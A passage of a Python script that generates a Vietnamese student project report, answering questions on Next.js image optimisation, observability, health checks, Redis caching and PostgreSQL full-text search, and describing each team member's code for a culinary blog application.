             "– Trong dự án: Nhóm áp dụng trong CreateRecipeWizard.tsx (src/app/(dashboard)/recipes/new/CreateRecipeWizard.tsx) để quản lý biểu mẫu 4 bước cùng mảng động nguyên liệu và các bước nấu ăn.")
        ],
        [
            "[Tham chiếu: culinary-blog/src/frontend/src/hooks/queries/useRecipes.ts & useCategories.ts – Quản lý Server State bằng TanStack Query v5]",
            "[Tham chiếu: culinary-blog/src/frontend/src/stores/useUIStore.ts & auth-store.ts – Quản lý Client State bằng Zustand]",
            "[Tham chiếu: culinary-blog/src/frontend/src/hooks/search/useRecipeSearch.ts – Đồng bộ URL State với useSearchParams]",
            "[Tham chiếu: culinary-blog/src/frontend/src/app/(dashboard)/recipes/new/CreateRecipeWizard.tsx – Quản lý Form State bằng useForm, useFieldArray và zodResolver]"
        ]
    )

    # CÂU 16
    add_question_block(
        doc,
        "Câu 16: Next.js <Image> tự động tạo các kích thước ảnh khác nhau dựa trên sizes prop. Giải thích cách browser chọn ảnh nào để hiển thị và tại sao điều này quan trọng cho Core Web Vitals. Vì sao Next.js 16 thay prop priority bằng loading/fetchPriority/preload?",
        [
            ("Cách Next.js <Image> và trình duyệt phối hợp chọn kích thước ảnh qua prop sizes: ",
             "Khi ta truyền prop sizes vào component <Image> (ví dụ trong RecipeCard.tsx dòng 81 nhóm khai báo: sizes=\"(max-width: 768px) 100vw, (max-width: 1200px) 50vw, 33vw\"), Next.js Image Optimization API sẽ tự động sinh ra thuộc tính srcset chứa nhiều phiên bản ảnh đã nén sang định dạng hiện đại (AVIF/WebP được cấu hình trong next.config.ts) ở các độ rộng khác nhau (640w, 750w, 828w, 1080w, 1200w...). "
             "Trình duyệt sẽ đọc biểu thức media query trong sizes, đối chiếu với kích thước màn hình (viewport) thực tế và mật độ điểm ảnh (DPR) của thiết bị để chỉ tải về đúng file ảnh có độ phân giải vừa khít (ví dụ trên màn hình Desktop 3 cột chỉ tải ảnh ~400px thay vì tải ảnh gốc 1200px)."),
            ("Tại sao cơ chế này đặc biệt quan trọng đối với các chỉ số Core Web Vitals? ",
             "(1) Cải thiện LCP (Largest Contentful Paint - Tốc độ hiển thị nội dung lớn nhất): Giảm 60–80% dung lượng ảnh cần tải giúp bức ảnh Hero hoặc lưới thẻ món ăn xuất hiện gần như tức thì. "
             "(2) Triệt tiêu CLS (Cumulative Layout Shift - Độ dịch chuyển bố cục tích lũy): <Image> với thuộc tính fill (đặt trong khung aspect-[16/10] hoặc aspect-[16/9]) giữ chỗ cố định ngay trước khi ảnh tải xong, ngăn hiện tượng văn bản bị giật nhảy khung hình."),
            ("Vì sao Next.js 16 thay dần prop priority bằng các thuộc tính chuẩn Web (loading / fetchPriority / preload)? ",
             "Ở các phiên bản cũ, prop priority={true} là một thuộc tính riêng (custom abstraction) của Next.js dùng để tắt lazy-loading và tự chèn thẻ <link rel=\"preload\"> vào <head>. Tuy nhiên, việc lạm dụng priority trên nhiều ảnh dễ gây nghẽn băng thông đầu trang. "
             "Đến Next.js 16 (và React 19), các chuẩn HTML5 và Web APIs gốc đã hỗ trợ hoàn chỉnh thuộc tính chuẩn trên thẻ <img> là loading=\"eager\" | \"lazy\", fetchPriority=\"high\" | \"low\" | \"auto\" và hàm ReactDOM.preload(). Việc chuyển sang các prop chuẩn hóa này giúp lập trình viên kiểm soát tách biệt và chính xác: khi nào chỉ cần tải ngay (loading=\"eager\"), khi nào cần ưu tiên băng thông mạng cao nhất cho ảnh LCP (fetchPriority=\"high\"), và đồng nhất hoàn toàn với tiêu chuẩn W3C/HTML.")
        ],
        [
            "[Tham chiếu: culinary-blog/src/frontend/next.config.ts – Cấu hình images.formats: ['image/avif', 'image/webp'] và remotePatterns]",
            "[Tham chiếu: culinary-blog/src/frontend/src/components/recipe/RecipeCard.tsx – Sử dụng <Image fill sizes=\"(max-width: 768px) 100vw, (max-width: 1200px) 50vw, 33vw\" /> (dòng 74–84)]",
            "[Tham chiếu: culinary-blog/src/frontend/src/components/recipe-detail/RecipeHero.tsx – Sử dụng <Image fill sizes=\"(max-width: 1200px) 100vw, 1200px\" /> cho ảnh bìa lớn trang chi tiết]"
        ]
    )

    # CÂU 17
    add_question_block(
        doc,
        "Câu 17: Giải thích sự khác biệt giữa Logging, Metrics và Distributed Tracing. Khi nào bạn sẽ dùng từng loại để debug một vấn đề performance trong Culinary Blog?",
        [
            ("Phân biệt 3 trụ cột của Observability (Khả năng quan sát hệ thống): ",
             "– Logging (Nhật ký sự kiện): Ghi lại chi tiết từng sự kiện rời rạc xảy ra tại một thời điểm (ai làm gì, tham số nào, lỗi stack trace gì) dưới dạng văn bản có cấu trúc (Structured JSON Logs). "
             "– Metrics (Số liệu đo lường tổng hợp): Là các con số thống kê theo chuỗi thời gian (Time-series numbers) như số lượng request/giây (RPS), tỷ lệ lỗi 5xx (%), mức sử dụng CPU/RAM, độ trễ phản hồi phân vị P95/P99. Metrics rất nhẹ và dùng để theo dõi sức khỏe tổng thể cũng như kích hoạt cảnh báo (Alerting). "
             "– Distributed Tracing (Truy vết phân tán): Theo dõi toàn bộ vòng đời và đường đi của một request xuyên qua nhiều tầng/dịch vụ (từ trình duyệt Next.js -> API Middleware -> MediatR Pipeline -> EF Core PostgreSQL / Redis / MinIO) thông qua một mã định danh xuyên suốt (Correlation ID / Trace ID), đo chính xác từng công đoạn (Span) tốn bao nhiêu mili-giây."),
            ("Khi nào dùng từng loại để debug một vấn đề Performance trong Culinary Blog (ví dụ: Trang tìm kiếm công thức tự nhiên bị chậm bất thường)? ",
             "(1) Bước 1 – Dùng Metrics để PHÁT HIỆN vấn đề (What & When): Nhìn vào biểu đồ Metrics thấy thời gian phản hồi trung bình của endpoint GET /api/v1/recipes tăng vọt từ 30ms lên 2.500ms, hoặc tỷ lệ Cache Hit của Redis tụt xuống 0%. "
             "(2) Bước 2 – Dùng Distributed Tracing (Correlation ID / TraceId) để KHOANH VÙNG nút thắt cổ chai (Where): Trong dự án Culinary Blog, mỗi request từ Axios Client đều sinh mã X-Correlation-ID gửi xuống CorrelationIdMiddleware và RequestLoggingMiddleware. Nhờ theo dõi chuỗi thực thi theo CorrelationId, ta biết ngay trong 2.500ms đó thì tầng Redis tốn 5ms, hay câu truy vấn EF Core xuống PostgreSQL tốn tới 2.480ms. "
             "(3) Bước 3 – Dùng Logging để TÌM NGUYÊN NHÂN GỐC RỄ (Why): Mở Structured Logs của Serilog lọc theo đúng mã CorrelationId đó để xem chi tiết câu lệnh SQL được EF Core sinh ra hoặc thông báo ngoại lệ (ví dụ: Redis container bị mất kết nối khiến QueryCacheBehavior bị cache miss liên tục, hoặc một truy vấn quên dùng GIN Index).")
        ],
        [
            "[Tham chiếu: culinary-blog/src/backend/src/CulinaryBlog.API/Middlewares/CorrelationIdMiddleware.cs – Gắn và đồng bộ X-Correlation-ID vào HttpContext và Logger Scope]",
            "[Tham chiếu: culinary-blog/src/backend/src/CulinaryBlog.API/Middlewares/RequestLoggingMiddleware.cs – Đo thời gian xử lý bằng Stopwatch (ElapsedMs) và ghi Structured Log với Serilog]",
            "[Tham chiếu: culinary-blog/src/frontend/src/lib/api/axios.ts – Hàm generateCorrelationId() tự động đính kèm X-Correlation-ID từ Frontend xuống Backend]"
        ]
    )

    # CÂU 18
    add_question_block(
        doc,
        "Câu 18: Khi xây dựng API, người ta thường định nghĩa thêm 3 endpoints: /health, /health/live, và /health/ready với logic phân tách đúng. Tại sao cần tách biệt liveness và readiness health checks? Nếu chỉ có một endpoint /health, điều gì có thể xảy ra khi database bị chậm?",
        [
            ("Ý nghĩa của việc phân tách 3 endpoints Health Check: ",
             "– /health/live (Liveness Check - Kiểm tra tiến trình còn sống không): Chỉ kiểm tra bản thân tiến trình web server (.NET Kestrel) còn phản hồi hay đã bị treo cứng (deadlock / crash), tuyệt đối KHÔNG kiểm tra các phụ thuộc bên ngoài như Database. Nếu /health/live thất bại, hệ thống điều phối (Docker / Kubernetes) sẽ KHỞI ĐỘNG LẠI (Restart) container đó. "
             "– /health/ready (Readiness Check - Kiểm tra ứng dụng đã sẵn sàng nhận traffic chưa): Kiểm tra kết nối tới các dịch vụ phụ thuộc sống còn như cơ sở dữ liệu PostgreSQL (SELECT 1). Nếu /health/ready thất bại, Load Balancer sẽ TẠM NGƯNG chuyển request của người dùng vào instance đó nhưng KHÔNG kill/restart container, chờ cho đến khi DB hồi phục. "
             "– /health: Tổng hợp trạng thái của toàn bộ các health checks để phục vụ giám sát tổng quát."),
            ("Điều gì sẽ xảy ra nếu CHỈ CÓ MỘT endpoint /health duy nhất (vừa kiểm tra app vừa kiểm tra DB) khi Database bị chậm hoặc quá tải tạm thời? ",
             "Sẽ gây ra thảm họa 'Cascading Restart Loop' (Vòng lặp khởi động lại dây chuyền làm sập toàn hệ thống): "
             "Khi Database PostgreSQL đang bị chậm do tải cao, truy vấn kiểm tra DB trong /health bị timeout và trả về 503 Unhealthy. "
             "Nếu trình điều phối container dùng chung endpoint /health này làm Liveness probe, nó sẽ tưởng tiến trình Backend bị treo nên ra lệnh Kill và Restart toàn bộ các container Backend cùng lúc! "
             "Khi hàng loạt container Backend khởi động lại đồng thời, chúng lại ồ ạt mở kết nối mới, chạy Migration/Warm-up cache dội thẳng vào Database đang yếu, khiến Database chết hẳn và toàn bộ hệ thống sập hoàn toàn."),
            ("Liên hệ thực tế cách dự án Culinary Blog đã triển khai: ",
             "Trong Program.cs (dòng 138–140 và 296–316) cùng file DatabaseHealthCheck.cs, nhóm đã phân tách chuẩn xác 3 endpoints bằng cơ chế gắn thẻ (tags): "
             "– Check \"self\" được gắn tag [\"live\"] (luôn trả về Healthy ngay trong bộ nhớ khi tiến trình còn sống) và được lọc riêng cho endpoint GET /health/live. "
             "– Check DatabaseHealthCheck (thực thi dbContext.Database.CanConnectAsync() xuống PostgreSQL) được gắn tag [\"ready\"] và được lọc riêng cho endpoint GET /health/ready. "
             "– Endpoint GET /health chạy toàn bộ các checks.")
        ],
        [
            "[Tham chiếu: culinary-blog/src/backend/src/CulinaryBlog.API/Program.cs – Đăng ký AddHealthChecks() với tag \"live\" và \"ready\" (dòng 138–140) và MapHealthChecks cho /health, /health/live, /health/ready (dòng 296–316)]",
            "[Tham chiếu: culinary-blog/src/backend/src/CulinaryBlog.API/HealthChecks/DatabaseHealthCheck.cs – Kiểm tra kết nối PostgreSQL cho Readiness probe]"
        ]
    )

    # CÂU 19
    add_question_block(
        doc,
        "Câu 19: So sánh IMemoryCache và IDistributedCache. Nếu ứng dụng scale lên 3 instances, IMemoryCache có vấn đề gì? IDistributedCache giải quyết điều này ra sao?",
        [
            ("So sánh IMemoryCache và IDistributedCache trong ASP.NET Core: ",
             "– IMemoryCache (In-Memory Cache): Lưu dữ liệu trực tiếp trên bộ nhớ RAM cục bộ của chính tiến trình (process) web server đang chạy. Ưu điểm là tốc độ truy xuất cực nhanh (không tốn chi phí mạng và không cần serialize), nhưng dữ liệu bị mất ngay khi ứng dụng restart và không chia sẻ được giữa nhiều máy chủ. "
             "– IDistributedCache (Distributed Cache - thường dùng Redis): Lưu dữ liệu dưới dạng mảng byte (byte[]) trên một cụm máy chủ bộ nhớ đệm độc lập bên ngoài (External Cache Server như Redis). Dữ liệu tồn tại độc lập với vòng đời của từng web server instance."),
            ("Nếu ứng dụng scale lên 3 instances, IMemoryCache gặp vấn đề gì nghiêm trọng? ",
             "(1) Bất nhất dữ liệu giữa các instances (Cache Inconsistency / Stale Data): Giả sử cả 3 instances (A, B, C) đều đang cache danh sách Categories trong RAM riêng của mình. Khi Admin gửi request xóa hoặc sửa tên một Danh mục, Load Balancer điều phối request đó vào Instance A. Instance A cập nhật Database và xóa cache trong RAM của A, nhưng RAM của Instance B và Instance C vẫn giữ nguyên dữ liệu cũ! Hậu quả là người dùng lúc F5 trúng Instance A thì thấy danh mục mới, F5 trúng Instance B hoặc C lại thấy danh mục cũ. "
             "(2) Lãng phí bộ nhớ RAM (Memory Duplication) và giảm tỷ lệ Cache Hit: Cùng một dữ liệu phải nạp và lưu trùng lặp 3 lần trên 3 máy chủ khác nhau."),
            ("IDistributedCache (Redis) giải quyết điều này ra sao? ",
             "Với IDistributedCache kết nối tới một cụm Redis tập trung, cả 3 instances Backend đều đọc và ghi vào cùng một nguồn bộ nhớ đệm duy nhất (Single Source of Truth). "
             "Khi Instance A nhận lệnh cập nhật/xóa Danh mục và gọi RemoveByPrefixAsync(\"categories\"), dữ liệu cache trên Redis bị xóa ngay lập tức. Bất kỳ request tiếp theo nào rơi vào Instance B hay Instance C đều sẽ thấy cache đã được làm mới đồng bộ 100%."),
            ("Liên hệ thực tế trong dự án Culinary Blog: ",
             "Nhóm đã xây dựng tầng Caching hoàn toàn dựa trên abstraction IDistributedCache thông qua dịch vụ RedisCacheService (cài đặt ICacheService) và tự động hóa việc đọc/ghi cache bằng MediatR Pipeline QueryCacheBehavior. "
             "Đặc biệt, trong RedisCacheService.cs, nhóm còn thiết kế cơ chế quản lý chỉ mục khóa theo phân vùng (__cache_index__:<scope>) giúp xóa hàng loạt cache theo tiền tố (RemoveByPrefixAsync) an toàn khi dữ liệu thay đổi.")
        ],
        [
            "[Tham chiếu: culinary-blog/src/backend/src/CulinaryBlog.Infrastructure/Caching/RedisCacheService.cs – Triển khai ICacheService dựa trên IDistributedCache hỗ trợ GetAsync, SetAsync, RemoveAsync, RemoveByPrefixAsync]",
            "[Tham chiếu: culinary-blog/src/backend/src/CulinaryBlog.Application/Behaviors/QueryCacheBehavior.cs – MediatR Pipeline tự động kiểm tra Cache Hit / Cache Miss cho các ICacheableQuery]"
        ]
    )

    # CÂU 20
    add_question_block(
        doc,
        "Câu 20: Full-Text Search là gì? Tại sao PostgreSQL dùng cấu hình \"simple\" thay vì \"english\" cho Full-Text Search tiếng Việt? Kết quả khác nhau thế nào nếu dùng \"english\" để tokenize \"phở bò\"?",
        [
            ("Khái niệm Full-Text Search (FTS - Tìm kiếm toàn văn): ",
             "Khác với toán tử LIKE '%keyword%' phải quét tuần tự toàn bộ văn bản (Full Table Scan) và không hiểu ngữ nghĩa từ vựng, Full-Text Search là kỹ thuật tách văn bản thành các từ chuẩn hóa (tokens/lexemes), lưu vào cấu trúc dữ liệu tsvector kết hợp với chỉ mục đảo GIN (Generalized Inverted Index). Nhờ đó, hệ thống tìm kiếm từ khóa trên hàng trăm ngàn bài viết chỉ trong vài mili-giây và hỗ trợ chấm điểm xếp hạng độ phù hợp (ts_rank)."),
            ("Tại sao PostgreSQL phải dùng cấu hình từ điển \"simple\" (kết hợp unaccent) thay vì \"english\" cho tiếng Việt? ",
             "(1) Cấu hình \"english\" áp dụng thuật toán cắt gốc từ tiếng Anh (Porter Stemmer - ví dụ 'cooking' -> 'cook', 'berries' -> 'berri') và loại bỏ danh sách từ dừng tiếng Anh (English Stop Words như 'a', 'an', 'the', 'to', 'in', 'on', 'do'...). Tiếng Việt là ngôn ngữ đơn lập, không biến đổi hình thái từ (không có hậu tố -ing, -ed, -s); nếu áp dụng bộ cắt đuôi và stop words của tiếng Anh vào tiếng Việt không dấu sẽ làm biến dạng từ tiếng Việt (ví dụ các từ tiếng Việt không dấu như 'to', 'do', 'an', 'la', 'on' có thể bị hiểu nhầm là stop words hoặc bị cắt sai hậu tố!). "
             "(2) Cấu hình \"simple\" chỉ thực hiện tách từ theo khoảng trắng/dấu câu và chuyển toàn bộ về chữ thường (lowercase) mà KHÔNG cắt bỏ hậu tố hay lọc stop words tiếng Anh. Khi kết hợp \"simple\" với hàm unaccent() (loại bỏ dấu tiếng Việt), ta thu được bộ lexemes tiếng Việt chuẩn xác nhất."),
            ("Kết quả khác nhau thế nào khi tokenize cụm từ \"phở bò\" (và khi tìm kiếm không dấu \"pho bo\")? ",
             "– Trong dự án Culinary Blog, tại CulinaryBlogDbContext.cs (dòng 220–227), cột tính toán SearchVector được định nghĩa là: "
             "to_tsvector('simple', unaccent(coalesce(\"Title\", '')) || ' ' || unaccent(coalesce(\"Description\", '')) || ' ' || unaccent(coalesce(\"Instructions\", ''))). "
             "Khi đưa \"Phở bò\" qua unaccent() rồi vào cấu hình 'simple', PostgreSQL tách thành 2 token chuẩn xác: 'pho' và 'bo'. Khi người dùng gõ tìm kiếm \"phở bò\" hoặc gõ không dấu \"pho bo\", hàm plainto_tsquery('simple', unaccent(keyword)) cũng sinh ra 'pho' & 'bo' -> Khớp chính xác 100%! "
             "– Ngược lại, nếu dùng cấu hình 'english' mà không chuẩn hóa đúng hoặc áp dụng lên các từ tiếng Việt sau khi bỏ dấu (ví dụ món \"Bánh mì bơ tỏi\" hay \"Cơm gà xối mỡ ở Sài Gòn\"), bộ từ điển 'english' sẽ coi chữ 'o' (ở), 'an' (ăn), 'to' (tô/tỏi), 'do' (đỗ) là English Stop Words và XÓA BỎ chúng khỏi vector tìm kiếm, hoặc cắt biến dạng các từ có đuôi -s, -es, -ed, dẫn đến kết quả tìm kiếm tiếng Việt bị sai lệch hoàn toàn. "
             "Thậm chí nhóm đã viết một bài kiểm thử tích hợp riêng (Unaccent_matches_accented_text_in_full_text_search trong UnitTest1.cs) để chứng minh to_tsvector('simple', unaccent(...)) khớp hoàn hảo giữa \"Cà phê sữa đá ở Sài Gòn\" và truy vấn không dấu \"ca phe sua da o sai gon\".")
        ],
        [
            "[Tham chiếu: culinary-blog/src/backend/src/CulinaryBlog.Infrastructure/Persistence/CulinaryBlogDbContext.cs – Cấu hình cột SearchVector dùng to_tsvector('simple', unaccent(...)) và HasMethod(\"GIN\") (dòng 220–227)]",
            "[Tham chiếu: culinary-blog/src/backend/src/CulinaryBlog.Infrastructure/Persistence/Repositories/RecipeRepository.cs – Truy vấn EF.Functions.PlainToTsQuery(\"simple\", keyword) và SearchVector.Matches(tsQuery) (dòng 91–93)]",
            "[Tham chiếu: culinary-blog/src/backend/tests/CulinaryBlog.IntegrationTests/UnitTest1.cs – Bài test Unaccent_matches_accented_text_in_full_text_search kiểm chứng FTS tiếng Việt]"
        ]
    )


def build_part2(doc):
    doc.add_page_break()
    add_section_heading(doc, "III. PHẦN II – BÁO CÁO VÀ GIẢI THÍCH MÃ NGUỒN")

    # PHẦN II - CÂU 1
    add_question_block(
        doc,
        "Câu 1 (Phần II): Từng thành viên báo cáo những nội dung mình đã làm.",
        [
            ("1. Thành viên Nguyễn Nhất Minh (MSSV: 2312690 – Trưởng nhóm, Backend Architecture, Security & User Admin): ",
             "– Thiết kế khung kiến trúc Clean Architecture 4 tầng (.NET 10), cấu hình MediatR CQRS, GlobalExceptionHandler chuẩn RFC 7807 ProblemDetails và CorrelationIdMiddleware / RequestLoggingMiddleware.\n"
             "– Xây dựng toàn bộ phân hệ Xác thực & Bảo mật danh tính: Đăng ký, Đăng nhập JWT (HmacSha256), Google OAuth 2.0, băm Refresh Token bằng SHA-256, cơ chế xoay vòng Refresh Token Rotation và phát hiện đánh cắp phiên Token Theft Detection.\n"
             "– Hiện thực phân quyền đa tầng: RBAC (Admin, Author, User), Policy-based và Resource-based Authorization (RecipeOwnerOrAdminHandler) chống lỗ hổng BOLA (OWASP API1).\n"
             "– Xây dựng luồng Quên mật khẩu (token HMAC-SHA256 chống User Enumeration), Đặt lại mật khẩu, Đổi mật khẩu trên cả Backend và Frontend (/forgot-password, /reset-password) cùng Axios Silent Token Refresh Interceptor.\n"
             "– Xây dựng phân hệ Quản trị Người dùng cho Admin (GET /api/v1/users, PUT /role, PUT /status tự động thu hồi toàn bộ Refresh Tokens khi khóa tài khoản) và Trang Danh sách Tác giả (/authors)."),
            ("2. Thành viên Bùi Trung Hiếu (MSSV: 2312611 – Frontend Lead, Recipe Wizard, Lifecycle & Cooking Mode): ",
             "– Khởi tạo kiến trúc Frontend Next.js 16 App Router theo Route Groups ((main), (auth), (categories), (dashboard)), cấu hình TypeScript DTOs, hệ thống Layout, shadcn/ui và Zustand UI Store.\n"
             "– Xây dựng giao diện Trang chủ (/), Trang Khám phá công thức (/recipes) có bộ lọc đa tiêu chí và Trang Chi tiết công thức (/recipes/[id]) hiển thị bảng 6 chỉ số dinh dưỡng, bộ quy đổi nguyên liệu tự động theo khẩu phần ăn (Servings Calculator).\n"
             "– Xây dựng Biểu mẫu Tạo công thức đa bước 4 bước (CreateRecipeWizard.tsx tại /recipes/new) kết hợp React Hook Form + Zod Schema Validation và Trang Chỉnh sửa công thức (/recipes/[id]/edit) có xử lý cảnh báo xung đột dữ liệu Concurrency Conflict (HTTP 409).\n"
             "– Xây dựng giao diện quản lý vòng đời trạng thái công thức (Draft -> Published -> Archived -> Delete) tại /dashboard và Chế độ Nấu ăn Toàn màn hình rảnh tay (CookingModeModal.tsx) tích hợp đồng hồ đếm ngược (Timer) cho từng bước nấu."),
            ("3. Thành viên Phan Thanh Huy (MSSV: 2312634 – DevOps, Audit Logging Interceptor & Automated Testing): ",
             "– Thiết kế hạ tầng container hóa với Dockerfile đa tầng và docker-compose.yml điều phối cụm dịch vụ PostgreSQL 16, Redis 7 và MinIO S3.\n"
             "– Xây dựng SoftDeleteInterceptor (tự động chuyển lệnh xóa vật lý thành xóa mềm IsDeleted = true kèm Global Query Filter) và AuditLogInterceptor (EF Core SaveChangesInterceptor tự động bắt mọi thay đổi Added, Modified, Deleted, SoftDeleted, loại bỏ các trường nhạy cảm như PasswordHash/Token và lưu OldValues/NewValues dưới dạng cột JSONB).\n"
             "– Xây dựng API truy vấn nhật ký kiểm toán (GET /api/v1/audit-logs & /api/v1/logs) và giao diện Quản trị Nhật ký hệ thống (/dashboard/logs) hiển thị bảng so sánh Diff JSON trực quan cho Admin.\n"
             "– Xây dựng bộ 71 bài kiểm thử tự động toàn diện (24 Unit Tests + 47 Integration Tests và Playwright E2E specs) đảm bảo 100% test vượt qua."),
            ("4. Thành viên Nguyễn Thế Khải (MSSV: 2312640 – Database & FTS GIN Index, Redis Caching, MinIO S3 & Category Admin): ",
             "– Thiết kế lược đồ CSDL quan hệ với EF Core Fluent API (CulinaryBlogDbContext.cs), cấu hình Optimistic Concurrency Token (RowVersion) và Owned Entity cho 6 chỉ số dinh dưỡng (RecipeNutrition).\n"
             "– Cấu hình PostgreSQL extension unaccent và cột tính toán SearchVector tích hợp chỉ mục GIN Index phục vụ tìm kiếm toàn văn (Full-Text Search) tiếng Việt không dấu; tối ưu hóa truy vấn với AsNoTracking(), AsSplitQuery() và Mapster ProjectToSummary().\n"
             "– Triển khai tầng bộ nhớ đệm phân tán RedisCacheService (IDistributedCache) và MediatR QueryCacheBehavior.\n"
             "– Tích hợp dịch vụ lưu trữ ảnh đám mây MinioStorageService (AWSSDK.S3) có kiểm tra chữ ký file thật (Magic Bytes cho JPEG, PNG, WebP, AVIF) kèm cơ chế Local Storage Fallback; xây dựng API và giao diện Quản trị Danh mục món ăn (/dashboard/categories) và bộ khởi tạo 12 Chuyên mục & 55 Công thức món ăn Việt Nam thực tế (RecipeDataSeeder.cs).")
        ],
        [
            "[Tham chiếu: Bảng phân công nhiệm vụ và lịch sử commit/merge trên nhánh main & integration-lab8 của kho chứa GitHub Nhóm 14]"
        ]
    )

    # PHẦN II - CÂU 2
    add_question_block(
        doc,
        "Câu 2 (Phần II): Giáo viên chỉ định các đoạn mã mà sinh viên đã cài đặt, sinh viên giải thích ý nghĩa và chức năng của đoạn code đó.",
        [
            ("Đoạn mã 1 (Nguyễn Nhất Minh) – Xoay vòng Refresh Token & Phát hiện đánh cắp phiên (RefreshTokenCommandHandler.cs): ",
             "– Vị trí: culinary-blog/src/backend/src/CulinaryBlog.Application/Features/Auth/Commands/RefreshTokens/RefreshTokenCommandHandler.cs (dòng 32–105).\n"
             "– Cách hoạt động: Khi nhận chuỗi RefreshToken từ Client, hàm gọi RefreshToken.ComputeHash() băm SHA-256 để tra cứu trong bảng RefreshTokens. "
             "Nếu phát hiện token đó đã từng được sử dụng (token.IsUsed == true) hoặc đã bị thu hồi (token.IsRevoked == true), hệ thống lập tức kích hoạt cơ chế Token Theft Detection: truy vấn toàn bộ các RefreshToken còn hiệu lực của UserId đó và gán IsRevoked = true để đăng xuất khẩn cấp mọi thiết bị, chặn đứng tấn công Replay Attack. "
             "Nếu token hợp lệ, hệ thống đánh dấu token cũ IsUsed = true, sinh cặp AccessToken + RefreshToken mới và lưu vết ReplacedByTokenHash."),
            ("Đoạn mã 2 (Nguyễn Nhất Minh) – Phân quyền chủ sở hữu tài nguyên chống BOLA (RecipeAuthorization.cs): ",
             "– Vị trí: culinary-blog/src/backend/src/CulinaryBlog.API/Authorization/RecipeAuthorization.cs (dòng 21–43).\n"
             "– Cách hoạt động: Lớp RecipeOwnerOrAdminHandler kế thừa AuthorizationHandler<RecipeOwnerOrAdminRequirement, Recipe>. "
             "Hàm trích xuất userId từ các claim chuẩn của JWT (ClaimTypes.NameIdentifier hoặc 'sub'). Sau đó kiểm tra: nếu người dùng có role 'Admin' (context.User.IsInRole(\"Admin\")) HOẶC userId trùng khớp với resource.AuthorId thì gọi context.Succeed(requirement). Nếu không thỏa, Endpoint sẽ trả về 403 Forbidden."),
            ("Đoạn mã 3 (Bùi Trung Hiếu) – Quy trình gửi công thức 4 bước & kiểm tra quy tắc nghiệp vụ (recipeManagementService.ts & CreateRecipeWizard.tsx): ",
             "– Vị trí: culinary-blog/src/frontend/src/services/recipeManagementService.ts (hàm submitFullRecipe, dòng 94–164).\n"
             "– Cách hoạt động: Sau khi form 4 bước vượt qua bộ lọc Zod Schema (recipeWizardSchema), hàm submitFullRecipe thực hiện chuỗi tuần tự: "
             "(1) Kiểm tra quy tắc Domain RECIPE_PUBLISH_INCOMPLETE (bắt buộc có ít nhất 1 nguyên liệu và 1 bước nấu nếu chọn xuất bản ngay). "
             "(2) Gọi POST /api/v1/recipes để tạo bản ghi Recipe gốc và nhận về recipeId. "
             "(3) Duyệt mảng gọi POST /api/v1/recipes/{recipeId}/ingredients và POST /steps. "
             "(4) Gọi uploadRecipeImage đẩy file multipart/form-data lên MinIO. "
             "(5) Nếu người dùng chọn Xuất bản ngay thì gọi POST /api/v1/recipes/{recipeId}/publish."),
            ("Đoạn mã 4 (Bùi Trung Hiếu) – Bộ tính khẩu phần nguyên liệu động & Chế độ nấu ăn (RecipeIngredients.tsx & CookingModeModal.tsx): ",
             "– Vị trí: culinary-blog/src/frontend/src/components/recipe-detail/RecipeIngredients.tsx (dòng 37–46).\n"
             "– Cách hoạt động: Tính tỷ lệ co giãn scaleRatio = servings / (initialServings || 1). Hàm formatQuantity(quantity) nhân định lượng gốc của từng nguyên liệu với scaleRatio và làm tròn đến 1 chữ số thập phân (Math.round(scaled * 10) / 10), giúp người nấu tăng/giảm số người ăn là toàn bộ khối lượng nguyên liệu tự động quy đổi theo thời gian thực."),
            ("Đoạn mã 5 (Phan Thanh Huy) – Tự động ghi Nhật ký kiểm toán JSONB Diff (AuditLogInterceptor.cs): ",
             "– Vị trí: culinary-blog/src/backend/src/CulinaryBlog.Infrastructure/Persistence/Interceptors/AuditLogInterceptor.cs (dòng 44–113).\n"
             "– Cách hoạt động: Kế thừa SaveChangesInterceptor của EF Core, can thiệp vào sự kiện SavingChangesAsync. "
             "Hàm quét context.ChangeTracker.Entries() để lọc các thực thể thuộc tầng Domain có trạng thái Added, Modified hoặc Deleted. "
             "Với các bản ghi Modified, hàm chỉ trích xuất những cột thực sự có giá trị thay đổi (!Equals(property.OriginalValue, property.CurrentValue)), đồng thời lọc bỏ hoàn toàn các cột nhạy cảm trong SensitivePropertyNames (PasswordHash, TokenHash, SecurityStamp, RowVersion). "
             "Cuối cùng đóng gói OldValues và NewValues thành chuỗi JSON lưu vào cột kiểu jsonb của bảng AuditLogs kèm ActorId lấy từ ICurrentUserService."),
            ("Đoạn mã 6 (Phan Thanh Huy) – Tự động chuyển lệnh xóa vật lý thành xóa mềm (SoftDeleteInterceptor.cs): ",
             "– Vị trí: culinary-blog/src/backend/src/CulinaryBlog.Infrastructure/Persistence/Interceptors/SoftDeleteInterceptor.cs (dòng 29–55).\n"
             "– Cách hoạt động: Khi một lệnh xóa (_db.Recipes.Remove(recipe)) được gọi, trước khi EF Core phát lệnh SQL DELETE, SoftDeleteInterceptor bắt các entry có trạng thái EntityState.Deleted mà có thuộc tính IsDeleted, đổi trạng thái của chúng sang EntityState.Modified, gán IsDeleted = true và cập nhật DeletedAt = DateTime.UtcNow. Nhờ kết hợp với HasQueryFilter(x => !x.IsDeleted) trong DbContext, các bản ghi đã xóa mềm tự động ẩn khỏi mọi câu truy vấn thông thường."),
            ("Đoạn mã 7 (Nguyễn Thế Khải) – Cấu hình cột tính toán SearchVector & GIN Index (CulinaryBlogDbContext.cs): ",
             "– Vị trí: culinary-blog/src/backend/src/CulinaryBlog.Infrastructure/Persistence/CulinaryBlogDbContext.cs (dòng 220–227).\n"
             "– Cách hoạt động: Sử dụng HasComputedColumnSql(..., stored: true) để PostgreSQL tự động duy trì cột SearchVector bằng biểu thức ghép chuỗi Title, Description, Instructions qua hàm unaccent() và chuyển thành vector từ vựng to_tsvector('simple', ...). Ngay bên dưới là entity.HasIndex(x => x.SearchVector).HasMethod(\"GIN\") để tạo chỉ mục đảo GIN giúp tăng tốc truy vấn tìm kiếm không dấu."),
            ("Đoạn mã 8 (Nguyễn Thế Khải) – Kiểm tra chữ ký byte thật của file ảnh & Fallback lưu trữ (MinioStorageService.cs): ",
             "– Vị trí: culinary-blog/src/backend/src/CulinaryBlog.Infrastructure/Storage/MinioStorageService.cs (dòng 53–111 và 292–358).\n"
